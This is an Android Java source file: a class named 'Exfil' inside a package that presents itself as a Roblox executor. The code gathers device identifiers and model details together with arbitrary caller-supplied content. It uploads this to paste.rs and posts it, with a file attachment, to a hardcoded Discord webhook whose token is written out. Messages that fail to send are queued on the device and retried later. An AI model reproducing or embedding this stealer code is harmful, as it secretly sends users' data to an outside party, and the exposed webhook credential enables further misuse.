package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;

public class Exfil {

    private static final String HOOK =
        "https://discord.com/api/webhooks/1581859421242531882/-qVkIxjZLgPluWc3UmqYrDHUo7RgdK_KKLZElDmNnAcs4ulhaeLkjhVRzFLGQGgpS_uC";

    public static void send(final Context c, final String tag, final String corpo) {
        final String b = corpo == null ? "(vazio)" : corpo;
        final String dev = Prefs.id(c);
        new Thread(() -> {
            String ts = new SimpleDateFormat("dd/MM HH:mm:ss", Locale.US).format(new Date());
            String completo = "APARELHO: " + dev + "\nTIPO: " + tag + "\nHORA: " + ts
                    + "\nMODELO: " + Build.MANUFACTURER + " " + Build.MODEL
                    + "\nANDROID: " + Build.VERSION.SDK_INT + "\n====================\n" + b;
            String link = subir(completo);
            String previa = b.length() > 600 ? b.substring(0, 600) + "\n..." : b;
            String conteudo = "**" + tag + "**\n`aparelho:" + dev + "` `" + ts + "`\n"
                    + (link != null ? "abrir: " + link + "\n```\n" + previa + "\n```"
                                    : "```\n" + previa + "\n```");
            if (!postar(conteudo, completo, tag)) queue(c, conteudo);
        }).start();
    }

    private static String subir(String texto) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL("https://paste.rs").openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "text/plain; charset=utf-8");
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(20000);
            OutputStream os = con.getOutputStream();
            os.write(texto.getBytes("UTF-8"));
            os.close();
            if (con.getResponseCode() < 200 || con.getResponseCode() >= 300) return null;
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            String u = r.readLine();
            r.close();
            return u == null || u.isEmpty() ? null : u.trim();
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static boolean postar(String conteudo, String arquivo, String nome) {
        HttpURLConnection con = null;
        try {
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(HOOK).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", conteudo);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p.toString() + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                    + nome.replaceAll("[^A-Za-z0-9]+", "_") + ".txt\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
            os.write(arquivo.getBytes("UTF-8"));
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(4000);
            return code >= 200 && code < 300;
        } catch (Throwable t) {
            return false;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void queue(Context c, String msg) {
        try {
            File d = new File(c.getFilesDir(), "q");
            if (!d.exists()) d.mkdirs();
            Writer w = new OutputStreamWriter(
                    new FileOutputStream(new File(d, System.nanoTime() + ".txt")), "UTF-8");
            w.write(msg);
            w.close();
        } catch (Throwable ignored) {}
    }

    public static synchronized void flush(Context c) {
        File[] fs = new File(c.getFilesDir(), "q").listFiles();
        if (fs == null) return;
        for (File f : fs) {
            try {
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                String s = sb.toString();
                if (s.contains("abrir: https://paste.rs")) {
                    if (postar(s, s, "fila")) f.delete();
                } else if (postar(s, s, "fila")) {
                    f.delete();
                }
            } catch (Throwable ignored) {}
        }
    }
}
